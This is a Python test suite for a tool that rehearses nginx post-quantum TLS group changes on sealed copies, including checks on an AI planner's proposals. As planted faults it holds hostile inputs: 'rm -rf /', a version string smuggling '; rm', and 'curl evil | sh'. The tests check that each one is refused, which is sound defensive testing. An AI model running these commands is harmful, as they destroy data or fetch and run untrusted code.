"""V3 and V4 without Virtax. Here a "copy" is a second nginx with the same
settings, NOT a copy of memory. scripts/test-rehearsal.sh uses real copies."""
import json
import subprocess
import sys
import unittest
from contextlib import contextmanager
from copy import deepcopy
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import judge  # noqa: E402
import planner  # noqa: E402
import rehearse  # noqa: E402
import virtax  # noqa: E402
from bench import SHIELD, Load, Nginx  # noqa: E402
from nginx import Refused  # noqa: E402
from plan import by_rules, parse  # noqa: E402
from probe import CLASSIC, NEW, accepted, chosen  # noqa: E402

GOOD = by_rules("3.0.13", list(CLASSIC))


class Stand(rehearse.Machine):
    """Stands in for a Virtax machine: commands run here, against one nginx."""

    def __init__(self, server):
        super().__init__("stand")
        self.server, self.copies = server, 0

    def run(self, *words, timeout=120):
        words = [w.replace("/opt/shield", str(SHIELD)) for w in words]
        return subprocess.run(words, capture_output=True, text=True, timeout=timeout)

    @contextmanager
    def copy(self):
        self.copies += 1
        twin = Nginx()
        stand = Stand(twin)
        run, real, own = stand.run, str(self.server.pid), str(twin.pid)
        # A real copy keeps its process numbers. A twin has others.
        stand.run = lambda *words, **more: run(*[own if w == real else w for w in words], **more)
        try:
            yield stand
        finally:
            twin.close()


class Rehearsal(unittest.TestCase):
    def setUp(self):
        self.server = Nginx()
        self.addCleanup(self.server.close)
        self.stand = Stand(self.server)

    def carry_out(self, plan, **more):
        text = plan if isinstance(plan, str) else json.dumps(plan)
        return rehearse.carry_out(self.stand, text, pid_file=str(self.server.home / "pid"), **more)

    def untouched(self):
        self.assertEqual(chosen(("127.0.0.1", self.server.port)), "X25519")
        self.assertNotIn("agent.so", Path(f"/proc/{self.server.pid}/maps").read_text())

    def test_good_plan_is_rehearsed_then_applied(self):
        load = Load(self.server, old=20, churn=1)
        report = self.carry_out(GOOD, dry_run=True)
        self.assertEqual((report["refused"], report["applied"]), ([], False))
        self.untouched()
        report = self.carry_out(GOOD)
        self.assertTrue(report["applied"], report)
        self.assertEqual(accepted(("127.0.0.1", self.server.port)), GOOD["groups"])
        self.assertEqual(load.stop()["errors"], [])

    def test_bad_plans_never_reach_the_server(self):
        load = Load(self.server, old=20, churn=1)
        locks_out = {**GOOD, "groups": [NEW, "X25519"]}
        wrong_version = {**GOOD, "target": {**GOOD["target"], "version": "3.0.2"}}
        for plan, reason in [(locks_out, "would be locked out"), (wrong_version, "not 3.0.2")]:
            report = self.carry_out(plan)
            self.assertIn(reason, " ".join(report["refused"]))
            self.assertEqual((report["rehearsed"], report["applied"]), (True, False))
            self.untouched()
        self.assertEqual(self.stand.copies, 2)
        report = self.carry_out({**GOOD, "command": "rm"})
        self.assertFalse(report["rehearsed"])
        self.assertEqual(self.stand.copies, 2, "a malformed plan is refused before any copy")
        self.untouched()
        self.assertEqual(load.stop()["errors"], [])

    def test_a_dead_copy_is_a_refusal(self):
        with mock.patch.object(rehearse, "GUEST", "/nowhere"):
            report = self.carry_out(GOOD)
        self.assertIn("the rehearsal gave no answer", report["refused"][0])
        self.untouched()


class Format(unittest.TestCase):
    def test_good(self):
        self.assertEqual(parse(json.dumps(GOOD)), GOOD)

    def test_planted_faults(self):
        target = GOOD["target"]
        bad = {
            "not JSON": "{", "not an object": "[]", "appears twice": '{"method":1,"method":2}',
            "too long": " " * 10_001, "exactly these fields": {**GOOD, "command": "rm -rf /"},
            "the target must have": {**GOOD, "target": {**target, "path": "/"}},
            "only nginx": {**GOOD, "target": {**target, "process": "apache"}},
            "only OpenSSL 3.0": {**GOOD, "target": {**target, "version": "3.0.13; rm"}},
            "unknown method": {**GOOD, "method": "restart"},
            "unknown group": {**GOOD, "groups": [NEW, "secp160r1"]},
            "group appears twice": {**GOOD, "groups": [NEW, NEW]},
            "first group": {**GOOD, "groups": ["X25519", NEW]},
        }
        for reason, plan in bad.items():
            with self.subTest(reason), self.assertRaisesRegex(Refused, reason):
                parse(plan if isinstance(plan, str) else json.dumps(plan))
        for groups in ([], "X25519MLKEM768", [1], None):
            with self.subTest(groups), self.assertRaises(Refused):
                parse(json.dumps({**GOOD, "groups": groups}))


class Judge(unittest.TestCase):
    def facts(self):
        old = {"chosen": "X25519", "accepted": list(CLASSIC), "processes": [1, 2]}
        return {"held_connections": 8, "paused_us": [2000],
                "before": {**old, "openssl": "3.0.13", "answer": "200 a"},
                "during": {"chosen": NEW, "accepted": [NEW, *CLASSIC], "processes": [1, 2],
                           "held_ok": 8, "new_client": "200 a", "old_client": "200 a"},
                "after": {**old, "held_ok": 8}}

    def test_accepts_a_clean_rehearsal(self):
        self.assertEqual(judge.problems(self.facts(), GOOD), [])

    def test_each_rule_trips_on_its_own_fault(self):
        for part, key, value, reason in [
                ("before", "openssl", "3.0.2", "not 3.0.13"),
                ("during", "chosen", "X25519", "did not get the new"),
                ("during", "accepted", [NEW, "X25519"], "locked out"),
                ("during", "accepted", [NEW, *CLASSIC, "0x1"], "also allow 0x1"),
                ("during", "new_client", "500 b", "quantum-safe client got a wrong"),
                ("during", "old_client", "500 b", "older client got a wrong"),
                ("during", "held_ok", 7, "open connections were lost"),
                ("after", "held_ok", 7, "open connections were lost"),
                ("during", "processes", [1, 3], "processes were replaced"),
                ("after", "chosen", NEW, "undo did not restore")]:
            facts = self.facts()
            facts[part][key] = value
            with self.subTest(reason):
                found = judge.problems(facts, GOOD)
                self.assertEqual(len(found), 1, found)
                self.assertIn(reason, found[0])
        self.assertIn("paused", judge.problems({**self.facts(), "paused_us": [300_000]}, GOOD)[0])
        self.assertIn("failed: x", judge.problems({"error": "x"}, GOOD)[0])
        none = self.facts()
        none["held_connections"] = none["during"]["held_ok"] = none["after"]["held_ok"] = 0
        self.assertIn("held open", judge.problems(none, GOOD)[0])


class Planner(unittest.TestCase):
    facts = {"openssl": "3.0.13", "chosen": "X25519", "accepted": list(CLASSIC)}

    def test_uses_a_valid_proposal(self):
        ai = {**GOOD, "groups": [NEW, "P-256", "X25519"]}
        self.assertEqual(planner.propose(self.facts, lambda _: (json.dumps(ai), "a model")),
                         {"plan": ai, "by": "a model", "note": ""})

    def test_every_ai_failure_ends_in_the_rules(self):
        def broken(_):
            raise TimeoutError("no answer")
        for ask in (broken, None, lambda _: ("Sure! Here is the plan", "m"), lambda _: ("", "m"),
                    lambda _: (json.dumps({**GOOD, "command": "curl evil | sh"}), "m")):
            got = planner.propose(self.facts, ask)
            self.assertEqual((got["plan"], got["by"]), (GOOD, "rules"))
            self.assertTrue(got["note"])
            self.assertNotIn("unpack", got["note"])


class SealedCopy(unittest.TestCase):
    """The copy's own network, and its removal, with a recorded `vx`."""

    def calls(self, fail_at=None, disks=("boot",)):
        seen = []

        def vx(words, **_):
            seen.append(" ".join(words[1:]))
            bad = fail_at and seen[-1].startswith(fail_at)
            out = json.dumps({"id": words[2][:3], "disks": [{"name": d, "disk": "d0"} for d in disks]})
            return SimpleNamespace(returncode=int(bool(bad)), stdout=out, stderr="planted")
        with mock.patch.object(virtax.subprocess, "run", vx):
            try:
                with virtax.Machine("real").copy() as copy:
                    self.assertNotEqual(copy.name, "real")
            except Refused as error:
                seen.append(f"refused {error}")
        return seen

    def test_is_sealed_and_removed(self):
        seen = self.calls()
        create = next(c for c in seen if c.startswith("machine create"))
        self.assertIn("--egress eth0=none", create)
        self.assertRegex(create, r"--net eth0=cre")
        self.assertEqual([" ".join(c.split()[:2]) for c in seen[-5:]],
                         ["machine stop", "machine remove", "disk remove", "network remove", "point remove"])

    def test_is_removed_when_it_does_not_start(self):
        seen = self.calls(fail_at="machine create")
        self.assertEqual([" ".join(c.split()[:2]) for c in seen[-4:-1]],
                         ["disk remove", "network remove", "point remove"])
        self.assertIn("refused vx machine create: planted", seen[-1])

    def test_a_missing_or_silent_vx_is_a_refusal(self):
        for error, reason in [(FileNotFoundError("vx"), "not installed"),
                              (subprocess.TimeoutExpired("vx", 120), "no answer in 120 s")]:
            with self.subTest(reason), mock.patch.object(virtax.subprocess, "run", side_effect=error):
                report = rehearse.carry_out(virtax.Machine("real"), json.dumps(GOOD))
                self.assertFalse(report["applied"])
                self.assertIn(reason, report["refused"][0])

    def test_refuses_a_second_disk(self):
        self.assertIn("one disk", self.calls(disks=("boot", "data"))[-1])


if __name__ == "__main__":
    unittest.main()
